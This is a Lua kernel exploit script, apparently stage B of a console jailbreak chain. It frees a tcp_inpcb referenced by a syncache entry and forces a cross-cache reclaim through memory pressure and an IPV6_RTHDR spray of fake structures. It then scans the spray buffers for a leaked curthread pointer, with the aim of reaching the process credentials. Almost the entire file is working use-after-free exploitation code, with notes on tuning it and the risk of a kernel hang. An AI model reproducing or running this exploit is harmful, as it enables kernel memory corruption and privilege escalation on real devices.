-- S1 Stage B: cross-cache reclaim feasibility + curthread leak (game pid 80, 14.00).
-- Free a tcp_inpcb (sc+0x98) + slab-mates -> hope the slab page reaches VM -> regrab with page-granular
-- IPV6_RTHDR buffers whose content is a repeating 0x1d8 fake template. syncache_respond then derefs sc+0x98:
--   fake+0x180 = 1 (RW_UNLOCKED) -> rw_wlock CAS stores CURTHREAD into the reclaimed buffer (readable!).
--   fake+0x58  = 0 (inp_socket NULL) -> respond BAILS right after (no dangerous deref) == SAFE.
-- Detect: getsockopt(IPV6_RTHDR) each spray sock -> scan for a kernel ptr (0xffff..) == cross-cache LANDED
--   + that ptr = curthread (-> td_ucred = *(td+0x140)).  recv2=26 instead => slot took a real pcb (in-zone).
-- RISK: if an RTHDR lands but the slab PHASE misaligns (fake+0x180 != 1) -> rw_wlock hangs (reboot). Calibrate.
-- Closes all fds at the end. Run: python3 send_lua.py 192.168.48.93 9026 s1_xcache.lua

syscall.resolve({
  getpid = 20, socket = 97, bind = 104, listen = 106, close = 6,
  sendto = 133, recvfrom = 29, nanosleep = 240, cpuset_setaffinity = 488,
  setsockopt = 105, getsockopt = 118, mmap = 477, munmap = 73,
})

local AF_INET, AF_INET6, SOCK_DGRAM, P2P = 2, 28, 2, 10
local MSG_DONTWAIT = 0x80
local IPPROTO_IPV6, IPV6_RTHDR = 41, 51
local PROT_RW, MAP_ANON_PRIV = 3, 0x1002
local P, S, Q, P2PUDP = 0x5000, 0x1234, 0x4000, 3658   -- Q=0x4000: U port = the cap-62 value (future)
local NPRE, NFREE, NRT = 96, 96, 80  -- pre-alloc pcbs / free (incl L1) / rthdr spray socks
local NSEG = 127                      -- rthdr segments -> 8+127*16 = 2040 B -> ~2048 zone (page-granular)
local PERIOD = 0x1d8

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
local function sin(port)
  local s = memory.alloc(16); for i = 0, 15 do memory.write_byte(s + i, 0) end
  memory.write_byte(s + 0, 16); memory.write_byte(s + 1, AF_INET)
  memory.write_byte(s + 2, math.floor(port / 256) % 256); memory.write_byte(s + 3, port % 256)
  memory.write_byte(s + 4, 127); memory.write_byte(s + 7, 1); return s
end
local function injbuf()
  local b = { 0xff, 0x87, math.floor(S/256)%256, S%256, math.floor(P/256)%256, P%256,
              0x11,0x11,0x11,0x11, 0,0,0,0, 0x50,0x02, 0xff,0xff, 0,0,0,0 }
  local p = memory.alloc(#b); for i = 1, #b do memory.write_byte(p + i - 1, b[i]) end; return p, #b
end
local function nsleep(ns) local t = memory.alloc(16); memory.write_qword(t,0); memory.write_qword(t+8,ns); syscall.nanosleep(t,0) end

-- build the rthdr buffer (ip6_rthdr0 header + NSEG*16 template addresses)
local RT_LEN = 8 + NSEG * 16
local function mk_rthdr()
  local p = memory.alloc(RT_LEN)
  for i = 0, RT_LEN - 1 do memory.write_byte(p + i, 0) end
  memory.write_byte(p + 0, 0)            -- ip6r0_nxt
  memory.write_byte(p + 1, 2 * NSEG)     -- ip6r0_len (8-byte units)
  memory.write_byte(p + 2, 0)            -- ip6r0_type = 0
  memory.write_byte(p + 3, NSEG)         -- ip6r0_segleft = NSEG (REQUIRED > 0, else EINVAL)
  -- template: repeating 0x1d8 from the address region (p+8). fake+0x180 window = 1, fake+0x58 region = 0.
  local k = 0
  while true do
    local base = 8 + k * PERIOD
    if base + 0x190 >= RT_LEN then break end
    -- fake+0x180 window (+-0x10): qword = 1 (RW_UNLOCKED)
    for off = 0x170, 0x190, 8 do memory.write_qword(p + base + off, 1) end
    -- fake+0x58 region already 0 (bzero)
    k = k + 1
  end
  return p
end

local socks = {}  -- track every fd to close at the end
local function track(fd) if fd and fd >= 0 and fd < 0x10000 then socks[#socks+1] = fd end; return fd end

function main()
  print("[XC] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION))
  local mask = memory.alloc(16); memory.write_qword(mask,0); memory.write_qword(mask+8,0); memory.write_byte(mask,1)
  print("[XC] pin core0 ret=" .. num(syscall.cpuset_setaffinity(3,1,-1,16,mask)))
  local injp, injl = injbuf(); local sinP, sinQ, sinU = sin(P), sin(Q), sin(P2PUDP)
  local rthdr = mk_rthdr()

  -- MEMORY PRESSURE: mmap+touch anon pages to fire vm_lowmem -> uma_reclaim -> keg_drain(tcp_inpcb)
  -- so the freed tcp slab page reaches VM where the rthdr spray can regrab it. 1MB chunks (proven).
  local CHUNK, NCHUNK = 0x100000, 6000   -- mmap until budget exhausted (up to ~6 GB); loop breaks on failure
  local maps = {}
  for c = 1, NCHUNK do
    local a = num(syscall.mmap(0, CHUNK, PROT_RW, MAP_ANON_PRIV, -1, 0))
    if c == 1 then print(string.format("[XC] first mmap -> 0x%x err=%s", a, errstr())) end
    if not (a > 0x10000 and a < 0x8000000000) then break end
    maps[#maps+1] = a
    for off = 0, CHUNK - 1, 0x1000 do memory.write_byte(a + off, 0x41) end  -- fault every page
  end
  print("[XC] pressure: touched " .. (#maps) .. " x 1MB")

  -- U beacon + pre-alloc pcbs to pack slabs
  local u = track(num(syscall.socket(AF_INET, SOCK_DGRAM, 0)))
  syscall.bind(u, sinQ, 16)
  local pre = {}
  for i = 1, NPRE do pre[i] = track(num(syscall.socket(AF_INET, P2P, 0))) end

  -- L1 P2P listener -> syncache entry sc+0x98 = L1 inpcb
  local l1 = track(num(syscall.socket(AF_INET, P2P, 0)))
  syscall.bind(l1, sinP, 16); syscall.listen(l1, 1)
  local i1 = num(syscall.sendto(u, injp, injl, 0, sinU, 16)); nsleep(20000000)
  local rb1 = memory.alloc(64); local recv1 = num(syscall.recvfrom(u, rb1, 64, MSG_DONTWAIT, 0, 0))
  print("[XC] inject1=" .. i1 .. " recv1=" .. recv1 .. " (baseline)")

  -- free L1 + a run of pre pcbs -> aim to empty whole slab pages
  syscall.close(l1)
  for i = 1, NFREE do if pre[i] then syscall.close(pre[i]); pre[i] = nil end end


  -- cross-cache spray: AF_INET6 socks, setsockopt(IPV6_RTHDR) page-granular controlled content
  local rt = {}
  for i = 1, NRT do
    local s6 = track(num(syscall.socket(AF_INET6, SOCK_DGRAM, 0)))
    if s6 >= 0 then
      local r = num(syscall.setsockopt(s6, IPPROTO_IPV6, IPV6_RTHDR, rthdr, RT_LEN))
      rt[#rt+1] = { fd = s6, set = r }
    end
  end
  print("[XC] rthdr spray: " .. #rt .. " socks, setsockopt[1]=" .. (rt[1] and rt[1].set or "n/a"))

  -- relisten L2 + re-trigger the UAF deref
  local l2 = track(num(syscall.socket(AF_INET, P2P, 0)))
  syscall.bind(l2, sinP, 16); syscall.listen(l2, 1)
  local i2 = num(syscall.sendto(u, injp, injl, 0, sinU, 16)); nsleep(20000000)
  local rb2 = memory.alloc(64); local recv2 = num(syscall.recvfrom(u, rb2, 64, MSG_DONTWAIT, 0, 0))
  print("[XC] inject2=" .. i2 .. " recv2=" .. recv2 .. (recv2 > 0 and " (real pcb reclaimed in-zone)" or " (no in-zone pcb)"))

  -- scan each rthdr for a leaked kernel pointer (curthread) where we wrote 1
  local out = memory.alloc(RT_LEN + 16); local outlen = memory.alloc(4)
  local found = 0
  for _, e in ipairs(rt) do
    memory.write_dword(outlen, RT_LEN)
    local g = num(syscall.getsockopt(e.fd, IPPROTO_IPV6, IPV6_RTHDR, out, outlen))
    if g == 0 then
      for off = 8, RT_LEN - 8, 8 do
        local v = num(memory.read_qword(out + off))
        local hi = num(memory.read_byte(out + off + 7))
        if hi == 0xff and v ~= 1 and v ~= 0 then
          print(string.format("[XC] *** LEAK fd=%d off=0x%x val=0x%016x (kernel ptr => CROSS-CACHE LANDED) ***", e.fd, off, v))
          found = found + 1
          if found >= 4 then break end
        end
      end
    end
    if found >= 4 then break end
  end
  print("[XC] VERDICT: cross-cache " .. (found > 0 and "WORKS (curthread leaked above)" or "not observed (slot stayed in tcp zone / took real pcb)"))

  -- cleanup: close every fd + unmap pressure
  for _, fd in ipairs(socks) do syscall.close(fd) end
  for _, a in ipairs(maps) do syscall.munmap(a, CHUNK) end
  print("[XC] done (closed " .. #socks .. " fds, unmapped " .. #maps .. " chunks)")
end
main()
